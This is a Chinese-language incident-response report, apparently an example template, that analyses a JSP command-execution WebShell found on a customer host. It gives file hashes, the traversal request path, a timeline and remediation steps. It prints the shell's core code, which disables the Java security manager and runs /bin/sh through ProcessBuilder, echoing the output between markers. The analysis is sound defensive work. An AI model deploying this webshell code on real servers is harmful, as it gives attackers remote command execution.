---
title: 主机 WebShell 事件分析报告
subtitle: 客户版
tagline: JSP 命令执行型 WebShell 的代码、流量与处置建议
doc_label: 样本分析报告 · SAMPLE ANALYSIS
classification: 客户专用
classification_note: 本报告仅供客户内部使用，请勿对外转发。
author: 亚信智能应急响应中心
header: 客户专用  |  WebShell 事件分析报告
meta:
  - 报告编号: SR-EXAMPLE-AR-20261117
  - 关联工单: SR-EXAMPLE
  - 客户名称: 示例客户单位
  - 涉及产品: 云主机安全 DeepSecurity
  - 编制单位: 亚信智能应急响应中心
  - 报告日期: 2026 年 11 月 17 日
---

# 一、事件概述

2026 年 11 月 13 日 17:45（北京时间），客户主机 10.0.0.10 出现 JSP WebShell 访问与命令执行行为。现场提供的样本 `virus.txt` 是该 WebShell 的完整代码；代码通过 `ProcessBuilder` 调用 `/bin/sh` 执行硬编码命令，并以 `ZZOUT…ZZEND` 标记回显执行结果。

> **研判结论**
> 样本为 JSP 命令执行型 WebShell 完整文件，具备执行任意系统命令并回显结果的能力；现场 WebShell 已成功执行系统命令，需立即开展主机隔离、进程排查与凭据轮换。

# 二、样本基本信息

## （一）样本来源

样本由现场技术人员从工单附件 `virus.zip` 中提取。压缩包内仅包含 `virus.txt` 一个文件，解压后得到。

## （二）样本属性

| 项目 | 内容 |
|------|------|
| 文件名 | virus.txt |
| 文件类型 | 文本（JSP WebShell 代码） |
| 文件大小 | 487 字节 |
| 编码 / 换行 | UTF-8 / CRLF |
| MD5 | c96683391c02c0d6789635f32d9339f5 |
| SHA1 | 5d7c725ccf5c5a010275289d701bfdf653320a8f |
| SHA256 | 6ef74e9ae8e32aa3477978337533f4460a8bc552e904abab5df136f4ffee61d7 |

## （三）文件类型说明

样本为完整文本文件，内容为 JSP 命令执行 WebShell 的全部代码。文件不包含 PE/ELF 文件头，其危害性体现在 JSP 代码具备系统命令执行能力。

# 三、样本功能分析

## （一）代码结构

样本通过双花括号完成字符串转义，还原后的主体逻辑如下：

```java
<%try{System.setSecurityManager(null);}catch(Exception e){}%>
<%java.lang.Process p=new ProcessBuilder(new String[]{"/bin/sh","-c","<命令>"})
  .redirectErrorStream(true).start();p.waitFor();%>
<%java.io.InputStream is=p.getInputStream();byte[] b=new byte[262144];%>
<%out.print("ZZOUT:"+new String(b,0,off)+":ZZEND");%>
```

## （二）执行流程

1. 解除安全管理器：`System.setSecurityManager(null)` 尝试移除 Java 安全管理器限制。
2. 创建子进程：`ProcessBuilder` 启动 shell，执行生成阶段写入的固定命令，并将标准错误并入标准输出。
3. 等待并读取：`p.waitFor()` 等待命令结束，从进程输入流读取最多 262144 字节输出。
4. 回显结果：将执行结果包裹 `ZZOUT` 与 `ZZEND` 后写入 HTTP 响应。

## （三）行为特征

- 命令硬编码：命令以字符串形式写入 JSP，访问时不再接收外部参数。
- 参数伪装：请求中的 `funcCode`、`c`、`config` 参数不参与任何逻辑，仅用于模拟业务请求。
- 输出标记：`ZZOUT` 与 `ZZEND` 为结果解析边界，便于攻击者从响应中提取命令输出。
- 重复执行：每次访问均重新执行一次命令，无状态、无缓存。

> 说明：上述行为仅描述样本能力，不代表已确认的攻击者身份或完整攻击链。

# 四、现场流量关联分析

## （一）请求特征

| 项目 | 内容 |
|------|------|
| 请求方法 | GET |
| 请求路径 | /qycpwebda/mdd/../zqzqrzryr.jsp?funcCode=&c=1&config |
| Host | www.example.com |
| User-Agent | Mozilla/5.0 (Windows NT 10.0; Win64; x64) |
| 响应特征 | 响应体包含主机网卡信息，说明命令已成功执行 |

## （二）时间线

| 时间 | 事件 | 证据 |
|------|------|------|
| 11-13 17:45 | 首次访问 WebShell | Web 访问日志 |
| 11-13 17:46 | 执行 ifconfig | 响应体包含网卡信息 |
| 11-13 17:52 | 主机安全告警 | 云主机安全控制台 |

# 五、处置建议

- **立即隔离**：将受影响主机从业务网络隔离，保留内存与磁盘取证镜像。
- **进程与网络排查**：检查异常 `java` 子进程、外联连接与计划任务。
- **凭据轮换**：重置主机上出现过的所有账号口令与密钥。
- **规则补充**：将样本哈希与命令特征加入检测规则，并回溯同期访问日志。
- **修复入口**：排查 JSP 上传路径与目录权限，修复反序列化或文件上传漏洞。

# 六、结论

综合代码功能与流量证据，样本为恶意 JSP WebShell 完整文件，且已被实际利用。建议在完成主机隔离与取证后，按上述清单逐项处置，并对同网段主机开展同类样本排查。
